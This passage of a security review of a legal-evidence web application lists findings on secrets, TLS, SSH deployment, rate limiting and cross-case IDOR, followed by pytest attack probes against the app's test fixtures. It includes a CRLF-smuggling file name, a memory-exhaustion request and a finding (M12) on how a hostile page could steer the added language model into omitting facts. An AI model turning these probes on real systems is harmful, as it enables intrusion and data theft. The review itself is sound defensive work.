right password then gets: 429`): ten bad sign-ins a minute keep the whole office out. The production overlay
sets all three correctly and `prod` does refuse unsafe values (`config.py:62-74`); that check looks only for the
literal `:alip@` password. Fix: default `env` to `prod`; refuse to start in `prod` with `trusted_proxy_count`
0; one loud start-up line naming the mode.

**M10. Secrets in compose and in builds.** `docker-compose.yml:9` (`env_file: .env`) gives every backend
container the whole `.env`: `POSTGRES_PASSWORD` and `ALIP_BOOTSTRAP_ADMIN_PASSWORD` (visible in `docker
inspect`, kept until someone edits the file and recreates the containers). The bootstrap password does not
expire: it works until the first sign-in, whenever that is (`cli.py:42-54`). There is no `.dockerignore`: the
web image is built with the repository root as context (`docker-compose.yml:71-73`), so `.env`,
`backend/.devdata` and `data/` are sent to the builder, and `frontend/Dockerfile:8` (`COPY frontend/ ./`) copies
the host's `node_modules` over the result of `npm ci`. A database password containing `@ / # ?` breaks the URL
built at `docker-compose.yml:11`. Fix: only the needed variables per service; Docker secrets for the two
passwords; `.dockerignore` files; `create-admin` reads the password from standard input.

**M11. A reviewer can fill the disk, and interrupted uploads leave files behind.** No quota per user or case;
each upload may be 700 MB and each page becomes a 300-DPI PNG (`s1_ingest.py:42-46`), 6000 pages per book; the
database is on the same disk. `core/storage.py:53`: `incoming-*.part` files survive a killed API process (H1)
and nothing removes them: the "housekeeping check" named at `storage.py:92` does not exist in the code.
`services/books.py:83`: the original is moved into place before the transaction commits; if the commit fails,
the file stays with no row. Fix: a free-space check before accepting an upload, a total per case, a start-up
sweep of old `.part` files and of originals without a row.

**M12. With the model switched on, page text and page images of privileged papers leave the server, and
SECURITY.md still says nothing leaves.** Added during the review; read once.
- Where: `backend/app/llm.py:70-99` (Anthropic SDK client), `pipeline/s8b_llm.py:95-135` (page images of hard
  pages, 150 DPI JPEG), `:137-304`, `:351-401` (page text), `config.py` (`llm_enabled`, default **false**;
  `anthropic_api_key`), `runner.py:105-113` (four new stages in both phases).
- `CLAUDE.md` rule: "Privileged legal text must not be sent to any external service. Models run locally unless
  the user says otherwise." The code comments say the user decided this on 30 November 2026. I cannot verify
  that decision; the owner should confirm it is theirs. `docs/SECURITY.md` still states "Outbound network calls:
  None" and "No language model is called (D-09), so there is nothing for a document to instruct": both are now
  false whenever `ALIP_LLM_ENABLED=true`.
- Consequences to decide on, not defects in the code: the provider's retention and terms now apply to client
  papers; the API key sits in `.env` and reaches every backend container (`docker-compose.yml:9`); the worker
  needs outbound access, so M6's "make the network internal" becomes "allow only the API host".
- A hostile document and the model. What holds: the model has no tools; everything it returns is stored as a
  suggestion `llm:<model>`, which the database refuses as a confirmer; every row must quote words found on the
  cited page (`s8b_llm.py:74-78`); foreign-key fields are dropped (`:311`, `name.endswith("_id")`, the check
  `add_fact` lacks). What does not: for exactly the pages only the model could read, the "page text" the quote
  is checked against is the model's own transcription (`common.py:69`, `READING_ORDER` ends with `claude`), so
  on those pages the proof gate checks the model against itself. By reading. A page can also carry text meant to
  make the model leave things out; nothing detects an omission.
- Cost: each uploaded book can trigger up to 300 image calls plus one call per 12 pages and per span, and any
  reviewer can upload any number of books. There is no spending limit per day or per case.
- `backend/Dockerfile`: `anthropic>=2.14,<3` is installed outside `requirements.lock` and is not in
  `pyproject.toml`. `llm.py:93-94` passes a beta flag and a `fallbacks` argument I could not check against the
  SDK (not installed here).
- Fix: rewrite the two SECURITY.md sections and record the decision in `docs/DECISIONS.md` with the owner's
  name; show on the Jobs screen which pages were sent; a daily call budget; mark rows whose only supporting
  reading is the model's own, and never count those as proven.

**M13. The server deployment uses a self-signed certificate on a public port.** Added during the review; by
reading. `docker-compose.vps.yml:22` publishes `8300:8443` to every address; `deploy/server.vps.conf:2-3` says the
certificate is self-signed "so the browser warns once". Users are taught to click through a certificate
warning, after which they cannot tell the real server from someone in the middle (office Wi-Fi, an ISP, a hotel
network): that person gets the password and every paper. The `Strict-Transport-Security` header at `:14` has no
effect on a connection whose certificate the browser does not trust. `deploy/vps_smoke.py:44` signs in with
`verify=False`. The same machine also runs ALIP v1 and v2 (`docker-compose.vps.yml:1`): a break-in through either
reaches v3's volumes. Fix: a host name and a real certificate before the first real paper is uploaded; until
then reach it only through an SSH tunnel or a VPN, with the port bound to `127.0.0.1`.

**M14. The deployment script signs in as root with a password and accepts any host key.** Added during the
review; by reading `deploy/vps.py`. `:22` user `root`; `:32-40` password authentication (so root password login
is enabled on an internet-facing server); `:36` `AutoAddPolicy` accepts whatever key the server presents on
first contact, and the comment "the key is then pinned in known_hosts" is true only when `~/.ssh/known_hosts`
already exists (`:37-39`): if it does not, nothing is saved and every run accepts any key. The first connection
that is intercepted hands over the root password. `:21` and `deploy/vps_smoke.py:3,28` hard-code the server's
address into files that are meant to be pushed to GitHub. Fix: a key pair, a non-root deploy user, root login
and password login off in `sshd_config`, `RejectPolicy` with the host key recorded once by hand, the address
from the environment only.

### LOW

- **L14. HSTS is still not sent with the page.** `deploy/server.prod.conf:23` and `server.vps.conf:14` set it at
  server level; `location /` and `/assets/` have their own `add_header` lines (now through the include), so it
  is dropped there. API responses carry it (`main.py:103-104`). Fix: put it in a second include used by the
  TLS server blocks' locations. Also new: the CSP now has `style-src 'self' 'unsafe-inline'`
  (`deploy/alip-headers.conf`), weaker than what SECURITY.md describes.
- **L15. The forced change of the first administrator's password can be switched off.** New setting
  `bootstrap_admin_must_change` (`config.py`, used at `cli.py:51-52`): with it false, the password typed into
  `.env` stays the administrator's password, and `.env` is in every container (M10).
- **L1. The forced password change accepts the same password.** `core/security.py:172-179`. Proof: `'change' to
  the SAME password -> 200`, flag cleared. Fix: refuse `new == current`.
- **L2. Weak passwords pass.** `core/security.py:58-69`: `password1234`, `Qwerty123456`, `abcdef123456` have no
  "problems". Fix: an offline list of common passwords.
- **L3. A NUL character in any text field gives a 500, also to anonymous callers.** Proof: sign-in with
  `"nul\u0000"` -> 500; `POST /cases` -> 500. `main.py:129-135` treats it as unexpected and logs a stack trace
  each time. Fix: reject control characters in one shared validator.
- **L4. The Word export fails for good once a control character is in the data.** `services/export.py:75,89`.
  Proof: label with U+0001: `docx -> 500`, `pdf -> 200`. Text from a hostile page can do the same through an
  item description. Fix: strip the characters XML 1.0 forbids before writing.
- **L5. Database wording reaches the client.** `main.py:127,133`, `services/review.py:35`, `books.py:111`: the
  first line of the PostgreSQL message and the constraint name. No row contents (the `DETAIL` line is cut off).
  Schema names only, to signed-in users; it is also the oracle used in H4.
- **L6. GET requests with side effects.** `routes_evidence.py:156-168`: a reader's export writes an audit row
  each time (proof: 5 GETs, 5 rows), and no audit row written by `services/*` carries the address or request id
  (`ip recorded: None`; only the auth and admin routes pass `audit_ctx`). `routes_cases.py:179-185`:
  `verify-file` re-hashes up to 700 MB per GET. `SameSite=Strict` keeps other sites from triggering them. Fix:
  POST for both; set the audit context once in `current_user`.
- **L7. Sessions.** Any number of parallel sessions per user, old rows never removed; no `__Host-` cookie prefix;
  `change-password` lets someone holding a stolen session guess the current password at the general API rate
  (`routes_auth.py:77-82`). Session fixation is not possible (a new random token at every sign-in). Idle (2 h)
  and absolute (12 h) limits, sign-out, and revocation on password or role change work as claimed.
- **L8. Rate limiting in the app.** `main.py:40-58`: per process (two uvicorn workers double every limit), keyed
  by full address (an IPv6 /64 is unlimited addresses; nginx keys the same way); above 20 000 keys every request
  scans the whole table. Memory stays bounded. `X-Forwarded-For` handling is correct for the shipped nginx file,
  which overwrites the header (`alip-proxy.conf:6`; `[xff]` line in (a)).
- **L9. `ufw` does not restrict ports that Docker publishes.** `docs/RUNBOOK.md` step 2 and SECURITY.md open
  item 4 ("restrict the site to the office IP at the firewall"): Docker inserts its own rules ahead of ufw, so
  `80:8080` and `443:8443` (`docker-compose.prod.yml:21-22`) stay open to everyone whatever ufw says. Fix:
  `allow` / `deny` in nginx, rules in the `DOCKER-USER` chain, or the provider's firewall.
- **L10. TLS and the production server block.** `deploy/server.prod.conf`: no `ssl_ciphers`; `server_name` is a
  placeholder, there is no `default_server` refusing unknown hosts, and `:8` redirects to whatever `Host` was
  sent; `TLS_DIR=/etc/letsencrypt/live/<host>` holds symlinks into `../../archive` and a root-only key, which the
  unprivileged nginx cannot read (the tempting fix on the day is to make the private key world-readable); `:7`
  serves ACME from a folder nothing mounts; the health check (`docker-compose.yml:79`) asks port 8080 for
  `/healthz`, which in production is a redirect.
- **L11. Supply chain.** `backend/Dockerfile:23-24`: `pytesseract`, `pillow`, `rapidocr`, `onnxruntime`,
  `tokenizers` unpinned and installed after the lock file, free to move pinned packages; `requirements.lock` has
  versions but no hashes; base images pinned by tag, not digest. `.github/workflows/ci.yml:33,34,52,53,69,72`:
  actions pinned by tag, not commit, including the third-party `gitleaks/gitleaks-action@v2`, which receives
  `GITHUB_TOKEN`; `:43` `pip install pip-audit` unpinned. Workflow permissions are `contents: read` and the
  trigger is `pull_request`: OK. `pixeltable-pgserver` (embedded PostgreSQL) is dev-only, Windows-only and not
  in the image: OK.
- **L12. The upload is parsed by MuPDF inside the API process** (`core/storage.py:71`), the process that holds
  the credential of H2. Fix: open and count in the worker or in a short-lived child process with a memory limit.
- **L13. [FIXED during the review] Job recovery assumes one worker.** `runner.py:125-128`: a job is stale after 10 minutes without a
  heartbeat, and heartbeats happen only between stages. A second worker (the RUNBOOK allows one) would take
  running jobs away and mark them failed.

### INFO

- **I1. Injection: nothing found.** Every interpolated piece of SQL is static or allow-listed:
  `routes_cases.py:219-221` (two fixed column lists); `routes_review.py:244-249` and
  `evidence.py:148,151,163,166` (table from `EXTRACTION_TABLES`; column names from the catalogue for that table,
  minus the proof columns; values bound); `evidence.py:106-108` (one of two view names);
  `retrieval.py:36-42,67-99,135-144` (fixed columns, a constant); `s2_ocr.py:79`, `s6_duplicates.py:34`
  (constant list); `s8_extract.py:74,174,397,410` (allow-listed tables, four literal field names);
  `chunking.py:180`, `devserver.py:79` (driver parameters); `db/sqlfiles.py:13` (static migration files).
  `LIKE`: `retrieval.py:99` escapes `\`, `%`, `_`; `routes_admin.py:130` lets an administrator use wildcards in
  their own filter. `Content-Disposition` is built from integers and a checked literal
  (`routes_cases.py:194-195`, `routes_evidence.py:168`); the upload's file name reaches neither a header nor a
  path (proof: stored as `'passwd%0D%0AX-Injected 1.pdf'`, path `1/<sha256>.pdf`). Logs are JSON-encoded
  (`logging_setup.py:21`): no log injection. The PDF export escapes every value (proof: markup shown literally,
  no image fetched).
- **I2. Path handling: OK.** `storage.original_path` (hash pattern and `int(case_id)`), `resolve_under`
  (`storage.py:133-138`), image paths built by the worker from integers.
- **I3. Served files: OK.** Original: `application/pdf`, `attachment`, `nosniff`, `no-store`, CSP `default-src
  'none'`. Page image: `image/png`, `private, no-store`. PDF JavaScript and embedded files are never run or
  unpacked; they go back out only inside the original, as an attachment.
- **I4. Reads are not audited.** Downloading every original of a case leaves only access-log lines. SECURITY.md
  admits this for administrators only.
- **I5. `scripts/devserver.py` (public demo passwords).** It forces `ALIP_ENV=dev`, its own embedded database and
  `127.0.0.1`, creates the demo users only in an empty database, needs a Windows-only package, and is not copied
  into the image (`backend/Dockerfile:26-28`). It cannot put demo accounts into the production database. It has
  no guard of its own and would override an `ALIP_ENV=prod` already set.
- **I6. Small things.** `backend/.pgdata/` exists and is not in `.gitignore` (empty today). The worker health
  check (`docker-compose.yml:63`) tests that `/proc/1/cmdline` exists, which is always true.
  `docker-compose.prod.yml:20` needs a Compose version that knows `!override`. `os.chmod(target, 0o440)`
  (`storage.py:116`) does not stop the same user deleting or replacing the file on Linux; the hash check is the
  real control. CORS: only the configured origins get credentials (proof: evil origin preflight 400).
  `Cache-Control: no-store` is on every `/api` answer.

---

## (c) Route-by-route authorisation table

All paths are under `/api/v1`. Every non-GET route goes through `current_user`, which refuses a write without
the session's CSRF token (`deps.py:38`). Roles: R reader, V reviewer, A administrator.

| Route | Min role | How the case is checked | Verdict |
|---|---|---|---|
| GET `/health` | none | no case data | OK |
| GET `/docs`, `/openapi.json` | none (off only in `prod`) | no case data | WEAK (M9) |
| POST `/auth/login` | none | not applicable | WEAK (M3, H1) |
| POST `/auth/logout` | any session | not applicable | OK |
| GET `/auth/me` | any session | not applicable | OK |
| POST `/auth/change-password` | any session + current password | not applicable | WEAK (L1, L7) |
| GET `/admin/users` | A | not applicable | OK |
| POST `/admin/users` | A | not applicable | OK |
| PATCH `/admin/users/{user_id}` | A | last-administrator guard | OK |
| GET `/cases/{case_id}/members` | A | `open_case` | OK |
| POST `/cases/{case_id}/members` | A | `open_case`; user must exist and be active | OK |
| DELETE `/cases/{case_id}/members/{user_id}` | A | `open_case` | OK |
| GET `/admin/audit` | A | all cases, by design | OK |
| GET `/admin/audit/verify` | A | not applicable | WEAK (H2, M4) |
| GET `/law/sections` | R | global table | OK |
| POST `/law/sections/{section_id}/verify` | A | global table | OK |
| GET `/cases` | R | membership in SQL | OK |
| POST `/cases` | V | creator becomes a member | OK |
| GET `/cases/{case_id}` | R | `open_case` | OK |
| GET `/cases/{case_id}/reports` | R | `open_case`; shows `supplements_label` of a foreign report once linked | VULNERABLE through H4 |
| GET `/cases/{case_id}/check-summary` | R | `open_case` | OK |
| POST `/cases/{case_id}/books` | V | `open_case`, after the body was received | WEAK (H1, H6, M1, M11) |
| POST `/cases/{case_id}/books/supplementary` | V | `open_case`; `for_charge_sheet_id` checked (`books.py:58-60`), tested 422 | WEAK (H1) |
| GET `/books/{book_id}` | R | `case_of('book')` | OK (job errors: M7) |
| GET `/books/{book_id}/pages` | R | `case_of('book')` | OK |
| GET `/books/{book_id}/coverage` | R | `case_of('book')` | OK |
| POST `/books/{book_id}/continue` | V | `case_of('book')` | OK |
| POST `/books/{book_id}/finish` | V | `case_of('book')` and the database gate | WEAK (H5) |
| POST `/books/{book_id}/reopen` | A | `case_of('book')` | OK |
| GET `/books/{book_id}/verify-file` | V | `case_of('book')` | OK (L6) |
| GET `/books/{book_id}/file` | R | `case_of('book')`, tested 404 | OK |
| GET `/pages/{page_id}/image` | R | `case_of('page')` and `resolve_under` | OK |
| GET `/pages/{page_id}/ocr` | R | `case_of('page')` | OK |
| GET `/cases/{case_id}/jobs` | R | `open_case` | OK (M7) |
| GET `/jobs/{job_id}` | R | `case_of('job')` | WEAK (M7) |
| GET `/cases/{case_id}/search` | R | `open_case`; `c.case_id = :case` in every query; a foreign `book_id` or `charge_sheet_id` filter returns nothing | OK |
| GET `/cases/{case_id}/search/context` | R | `open_case`; chunk ids filtered by case twice (`retrieval.py:136,141`) | OK |
| GET `/segment-codes` | R | global table | OK |
| GET `/cases/{case_id}/seizures`, `/supplied`, `/register`, `/not-supplied-per-accused`, `/conflicts` | R | `open_case`; every query filtered by case | OK |
| POST `/cases/{case_id}/retally` | V | `open_case` | OK |
| POST `/tally/{tally_id}/confirm`, `/reject`, `/partial` | V | `case_of('tally')` and `_tally_in_case`; `handover_item_id` must already be a reference of that line | OK. A line with no seized item (UNLISTED) answers 404: unreachable, not exposed |
| POST `/cases/{case_id}/conflicts/decision` | V | `open_case`; the conflict must exist in that case's view | OK |
| GET `/cases/{case_id}/export/not-supplied.{fmt}` | R | `open_case`, tested 404 | OK (L4, L6) |
| POST `/cases/{case_id}/reports` | V | `open_case`; `book_id` checked; **`supplements_id` not checked** | VULNERABLE (H4) |
| POST `/extents/{extent_id}/confirm`, `/reject` | V | `case_of('extent')`, checked again in the service | OK |
| GET `/books/{book_id}/spans` | R | `case_of('book')` | OK |
| POST `/books/{book_id}/spans` | V | `case_of('book')`; `charge_sheet_id` checked; `parent_span_id` must be in the same book | OK |
| PATCH `/spans/{span_id}` | V | `case_of('span')`; same checks | OK (a span can be made its own parent: not refused) |
| POST `/spans/{span_id}/confirm`, `/unconfirm`, `/reject` | V | `case_of('span')` | WEAK (H5) |
| GET `/cases/{case_id}/status-board` | R | `open_case`; shows `other_label` of a foreign report once linked | VULNERABLE through H4 |
| PUT `/reports/{report_id}/status/{code}` | V | `case_of('report')`; **`other_charge_sheet_id` not checked** | VULNERABLE (H4) |
| GET `/cases/{case_id}/issues` | R | `open_case`; `i.case_id = :c` | OK |
| POST `/issues/{issue_id}/resolve` | V | `case_of('issue')` | OK |
| POST `/disagreements/{disagreement_id}/choose` | V | `case_of('disagreement')` | OK |
| PATCH `/pages/{page_id}/printed-number` | V | `case_of('page')` | OK |
| GET `/facts/tables` | R | catalogue only | OK |
| GET `/cases/{case_id}/facts` | R | `open_case` | OK |
| GET `/cases/{case_id}/facts/{table}` | R | `open_case`; table allow-list; `t.case_id = :c` | OK |
| POST `/cases/{case_id}/facts/{table}` | V | `open_case`; `span_id` and `supersedes` checked; **foreign-key columns in `values` not checked** | VULNERABLE (H4) |
| POST `/cases/{case_id}/facts/{table}/{fact_id}/confirm` | V | `open_case`; the row must have that `case_id` | OK |
| GET `/cases/{case_id}/header-sources` | R | `open_case` | OK |

The `must_change_password` gate (`deps.py:49`) is inside `require_role`, and every route except the four under
`/auth` uses `require_role`: it cannot be walked around (proof: 403 on every route tried, 200 only on
`/auth/me`). What a reader can cause: sessions, audit rows through the export (L6), work for exports and
searches. Nothing else.

---

## (d) The controls claimed in `docs/SECURITY.md`

| Claimed control | Result | Why |
|---|---|---|
| Every route except `/health` and `/auth/login` needs a session | PARTLY | True in `prod`. Elsewhere `/docs` and `/openapi.json` are public (M9). The body is read before the check (H1). |
| argon2id; lockout 5 / 15 min, committed; same answer and work for a wrong name and a wrong password; rate limits | PARTLY | argon2id t=3, m=64 MiB, p=4: confirmed. Lock committed: confirmed. "Same answer": not once locked; the lock is itself a denial of service (M3). |
| Opaque 256-bit token, only SHA-256 stored, HttpOnly + SameSite=Strict (+ Secure in prod), 12 h / 2 h, revoked on password or role change | CONFIRMED | Read and tested. `Secure` only when configured (M9). |
| CSRF: SameSite=Strict and a per-session token on every write | CONFIRMED | Every non-GET route passes `current_user`. Two GETs have side effects (L6). |
| Roles checked per route; the last administrator cannot be removed | CONFIRMED | Table in (c). |
| Reading another case: every id in a URL resolved and checked; 404 like a missing id; search filtered in SQL | PARTLY | URLs and search: confirmed. Three ids in request bodies are not checked (H4). |
| SQL injection: bound parameters, static SQL, allow-listed names | CONFIRMED | I1. |
| Hostile upload: magic bytes and opens; encrypted refused; size limited while streaming and by nginx; page limit; name is display only | PARTLY | True as far as it goes. No limit on page dimensions (M1) or on the length of a text line (H6); "while streaming" is after the whole body was stored (H1); the nginx limit is 705 MB for every route. |
| Path traversal | CONFIRMED | I2. |
| Tampering with evidence: stored once, read-only, hash in the database; hash, page count, case, file name immutable; OCR text cannot be overwritten; `verify-files` | PARTLY | Those columns: confirmed. Other columns, delete-and-insert, and the whole mechanism against the application's own role: not (M5, H2). |
| Audit log append-only, hash-chained, same transaction as the change | PARTLY | Same transaction: confirmed for every write route. Append-only and tamper-evident only against someone who cannot run SQL as the application (H2); the check depends on the time zone (M4). |
| A machine cannot "confirm" itself | PARTLY | A prefix deny-list, case-sensitive, missing on five columns (M5). Not reachable through the API. |
| Text in a document acting as an instruction: no language model is called | NOT CONFIRMED | True when first read. A Claude API client was added at 21:54 (M12); off by default. |
| Script injection: JSON API with `default-src 'none'`; web app CSP; text nodes; PDF export escapes | PARTLY | API headers and export: confirmed. Web app CSP: not sent when first read (H3), fixed by reading at 22:07, now with `'unsafe-inline'` for styles. Front-end rendering: not reviewed. |
| Leaking through errors and logs; docs off in production | PARTLY | An unexpected error shows a request id only: confirmed. Logs can hold SQL parameters; job tracebacks go to readers; the nginx error log has query strings (M7). |
| `Cache-Control: no-store` under `/api` | CONFIRMED | Seen on every response. |
| Database leak: no password, no session token stored; no host port | CONFIRMED | The CSRF token is stored in clear, which is harmless without the session token. |
| Backups AES-256 encrypted, passphrase kept off the server | NOT CONFIRMED | The script needs the passphrase on the server; no authentication (M8). Never run. |
| Containers: non-root, read-only root, capabilities dropped, no-new-privileges, limits on the worker | PARTLY | Written for `api`, `worker`, `web`; not for `db`. Never run. Read-only root plus tmpfs `/tmp` causes H1 and blocks the model download of M6. The backend network is not internal. |
| `prod` refuses unsafe settings | PARTLY | Confirmed for the three things it checks. Nothing makes `prod` the mode (M9). |
| Outbound network calls: "None" | NOT CONFIRMED | With the model on, page text and images go to the Claude API (M12). With it off: the OCR model files are now fetched at build time, but nothing in the network stops outbound calls (M6). |

---

## (e) What was not reviewed

- `frontend/src` (excluded: still being written). So "the front end renders paper text as text nodes", whether
  the built app works under `style-src 'self'` and `img-src 'self' blob: data:`, and how the browser keeps the
  CSRF token are unverified. `frontend/index.html` has no inline script or style, which is what the CSP needs.
- Nothing Docker-related was run: no image was built, nginx was not started, `backup.sh` and `restore_test.sh`
  were not executed. H3, M6, M8, L9, L10 come from reading the files and from the documented behaviour of nginx,
  Docker and openssl.
- RapidOCR, EasyOCR, Tesseract and bge-m3 are not installed here: their behaviour on hostile images, their need
  for writable folders and their model downloads were not observed.
- `pipeline/s3_compare_ocr.py`, `s4_index.py`, `s5_boundaries.py`, `s7_segments.py`, `s9` to `s12` and
  `rag/chunking.py` were read for SQL building and regular expressions only. Of `0005` to `0009`, only the
  constraints the findings rest on.
- Dependencies were not checked against a vulnerability database (this review made no network calls). MuPDF
  itself was not fuzzed.
- Concurrency attacks (parallel sign-ins against the counter, two uploads of one file) were reasoned about, not
  run. The 10.8 GB render of M1 was computed, not executed.
- The regular-expression sweep did not finish (see (a) item 5). Timed: `_ALONE`, `_AT_EDGE`, `_ROW`, the
  identifier patterns. Not timed: the patterns in `s5_boundaries.py`, `s8_extract.py`, `s9_seizure.py`,
  `rag/chunking.py`, `domain/values.py`. Several have the same "optional run, then optional run" shape
  (`s5_boundaries.py:30,32`, `s8_extract.py:312,328`, `s9_seizure.py:33,37`) and should be assumed slow until
  measured.
- The files added or changed after 21:54 (list at the top) were read once, `s8b_llm.py` in outline only, and
  the model client was not exercised (no key, SDK not installed, and no call to an outside service was made by
  this review). The server at the address in `deploy/vps.py` was not contacted.
- The time and size figures beyond the measured points (18 minutes, a day, 10.8 GB) are extrapolations from the
  measured growth, not observations.

---

## Appendix A: the attack tests and probes, as run

All of these lived in the operating system temp folder, never in the repository. They use the fixtures of
`backend/tests/conftest.py` (`-p tests.conftest`) and the synthetic papers of `tests/synth.py`. A test that
passes means the weakness was observed.

### `secreview_attacks.py`

```python
"""Security review attack attempts (throw-away). Run from backend/:
   .venv\\Scripts\\python.exe -m pytest -p tests.conftest <this file> -s -q -o python_files=secreview_attacks.py
Every test PRINTS what it observed; an assert states the weakness as found (test passes = weakness present)."""
from __future__ import annotations

import io
import time
from typing import Any

import pymupdf
import pytest
from fastapi.testclient import TestClient
from sqlalchemy import Engine

from app.core.security import create_user
from app.db.session import unit_of_work
from app.pipeline import runner
from tests import synth

PW = "a-long-test-passphrase-1"
API = "/api/v1"


class Session:
    def __init__(self, app: Any, username: str | None = None, password: str = PW) -> None:
        self.http = TestClient(app, base_url="https://testserver", raise_server_exceptions=False)
        self.csrf: str | None = None
        if username:
            r = self.http.post(f"{API}/auth/login", json={"username": username, "password": password})
            assert r.status_code == 200, r.text
            self.csrf = r.json()["csrf_token"]

    def get(self, path: str, **kw: Any) -> Any:
        return self.http.get(API + path, **kw)

    def send(self, method: str, path: str, **kw: Any) -> Any:
        return self.http.request(method, API + path, headers={"X-CSRF-Token": self.csrf or ""}, **kw)

    def post(self, path: str, **kw: Any) -> Any:
        return self.send("POST", path, **kw)


@pytest.fixture()
def app(engine: Engine, monkeypatch: pytest.MonkeyPatch) -> Any:
    synth.install_second_engine(monkeypatch)
    with unit_of_work("test") as c:
        create_user(c, "admin1", "Admin One", "administrator", PW, "test", must_change_password=False)
        create_user(c, "rev1", "Reviewer One", "reviewer", PW, "test", must_change_password=False)
        create_user(c, "rev2", "Reviewer Two", "reviewer", PW, "test", must_change_password=False)
        create_user(c, "read1", "Reader One", "reader", PW, "test", must_change_password=False)
        create_user(c, "newbie", "New User", "reviewer", PW, "test", must_change_password=True)
    from app.main import create_app

    return create_app()


def pdf(pages: list[str], name: str = "synthetic.pdf") -> dict[str, Any]:
    return {"file": (name, synth.pdf_stream(pages), "application/pdf")}


def two_cases(app: Any) -> dict[str, Any]:
    """rev1 owns case A, rev2 owns case B; each has one book and one hand-entered report."""
    a, b = Session(app, "rev1"), Session(app, "rev2")
    out: dict[str, Any] = {"a": a, "b": b}
    for key, s, label in (("A", a, "SYNTHETIC-A"), ("B", b, "SYNTHETIC-B-SECRET")):
        case = s.post("/cases", json={"label": label}).json()
        book = s.post(f"/cases/{case['id']}/books", files=pdf([f"synthetic page one of case {key} " * 5, "page two " * 10])).json()
        rep = s.post(f"/cases/{case['id']}/reports", json={"book_id": book["id"], "start_page": 1, "end_page": 2,
                                                             "label": f"SECRET-REPORT-LABEL-{key}", "fir_no": f"{key}-1/2001"})
        assert rep.status_code == 201, rep.text
        out[key] = {"case": case, "book": book, "report": rep.json()}
    return out


# ------------------------------------------------------------------ 1. body is read before authentication
def test_body_is_parsed_before_auth(app: Any) -> None:
    anon = Session(app)
    r1 = anon.http.post(f"{API}/cases", content=b"{not json", headers={"content-type": "application/json"})
    r2 = anon.http.post(f"{API}/cases/1/books", files={"wrong_field": ("x.pdf", io.BytesIO(b"A" * (3 * 1024 * 1024)), "application/pdf")})
    r3 = anon.http.post(f"{API}/cases/1/books", files={"file": ("x.pdf", io.BytesIO(b"A" * (3 * 1024 * 1024)), "application/pdf")})
    print("\n[body-before-auth] anon bad JSON ->", r1.status_code, "| anon multipart wrong field ->", r2.status_code,
          "| anon multipart right field ->", r3.status_code)
    assert r1.status_code == 422 and r2.status_code == 422      # the body was read and parsed before the 401
    assert r3.status_code == 401


def test_anon_big_json_is_buffered(app: Any) -> None:
    import tracemalloc

    anon = Session(app)
    body = b'{"username":"x","password":"' + b"A" * (40 * 1024 * 1024) + b'"}'
    tracemalloc.start()
    t = time.perf_counter()
    r = anon.http.post(f"{API}/auth/login", content=body, headers={"content-type": "application/json"})
    cur, peak = tracemalloc.get_traced_memory()
    tracemalloc.stop()
    print(f"\n[anon 40 MB JSON to /auth/login] status {r.status_code} in {time.perf_counter() - t:.2f}s, python peak alloc {peak / 1e6:.0f} MB")
    assert r.status_code == 422 and peak > 80e6


# ------------------------------------------------------------------ 2. lockout as DoS + enumeration
def test_lockout_dos_and_enumeration(app: Any) -> None:
    anon = Session(app)
    for _ in range(5):
        anon.http.post(f"{API}/auth/login", json={"username": "admin1", "password": "wrong-password-xxxx"})
    real = anon.http.post(f"{API}/auth/login", json={"username": "admin1", "password": PW})
    wrong_on_locked = anon.http.post(f"{API}/auth/login", json={"username": "admin1", "password": "zzzzzzzzzzzzzzz"})
    ghost = anon.http.post(f"{API}/auth/login", json={"username": "ghost", "password": "zzzzzzzzzzzzzzz"})
    print("\n[lockout] right password after 5 anonymous failures ->", real.status_code, real.json())
    print("[enumeration] wrong pw on locked REAL account ->", wrong_on_locked.json(), "| unknown account ->", ghost.json())
    assert real.status_code == 401 and wrong_on_locked.json() != ghost.json()


# ------------------------------------------------------------------ 3. IDOR
def test_idor_status_other_charge_sheet(app: Any) -> None:
    w = two_cases(app)
    a, A, B = w["a"], w["A"], w["B"]
    seen = None
    for status in ("MISFILED", "NOT_REPEATED", "COPY_ONLY"):
        r = a.send("PUT", f"/reports/{A['report']['id']}/status/M05", json={"status": status, "other_charge_sheet_id": B["report"]["id"]})
        print(f"\n[IDOR status] rev1 sets {status} pointing at case B's report ->", r.status_code, r.text[:160])
        if r.status_code == 200:
            seen = status
            break
    board = a.get(f"/cases/{A['case']['id']}/status-board").json()
    labels = [c.get("other_label") for c in board["cells"]]
    print("[IDOR status] other_label values now visible to rev1:", labels)
    assert seen and "SECRET-REPORT-LABEL-B" in labels


def test_idor_report_supplements_id(app: Any) -> None:
    w = two_cases(app)
    a, A, B = w["a"], w["A"], w["B"]
    r = a.post(f"/cases/{A['case']['id']}/reports", json={"book_id": A["book"]["id"], "start_page": 1, "end_page": 1, "label": "mine-2",
                                                          "fir_no": "A-1/2001", "report_type": "supplementary", "supplements_id": B["report"]["id"]})
    print("\n[IDOR supplements_id] ->", r.status_code, r.text[:200])
    reps = a.get(f"/cases/{A['case']['id']}/reports").json()
    print("[IDOR supplements_id] supplements_label values visible to rev1:", [x.get("supplements_label") for x in reps])
    assert r.status_code == 201 and "SECRET-REPORT-LABEL-B" in [x.get("supplements_label") for x in reps]


def test_idor_fact_foreign_keys(app: Any) -> None:
    w = two_cases(app)
    a, A, B = w["a"], w["A"], w["B"]
    span = a.post(f"/books/{A['book']['id']}/spans", json={"code": "M01", "start_page": 1, "end_page": 1, "charge_sheet_id": A["report"]["id"]})
    assert span.status_code == 201, span.text
    with unit_of_work("t") as c:
        fir_b = c.exec_driver_sql("SELECT id FROM alip.fir WHERE case_id = %s", (B["case"]["id"],)).scalar()
    fields = next(t for t in a.get("/facts/tables").json() if t["table"] == "fir_section")["fields"]
    print("\n[IDOR fact] fir_section fields:", [(f["name"], f["nullable"]) for f in fields])
    vals: dict[str, Any] = {"fir_id": fir_b}
    for f in fields:
        if not f["nullable"] and f["name"] not in vals:
            vals[f["name"]] = "x" if f["type"] == "text" else 1
    r = a.post(f"/cases/{A['case']['id']}/facts/fir_section", json={"span_id": span.json()["id"], "page_ref": 1, "value_as_written": "s. 1", "values": vals})
    print("[IDOR fact] rev1 writes a fir_section row with fir_id of CASE B ->", r.status_code, r.text[:300])
    missing = a.post(f"/cases/{A['case']['id']}/facts/fir_section", json={"span_id": span.json()["id"], "page_ref": 1, "value_as_written": "s. 1",
                                                                           "values": {**vals, "fir_id": 999999}})
    print("[IDOR fact] same with a fir_id that does not exist ->", missing.status_code, missing.text[:200])
    assert r.status_code == 201


def test_other_ids_are_404(app: Any) -> None:
    """Control: the direct routes do hold."""
    w = two_cases(app)
    a, B = w["a"], w["B"]
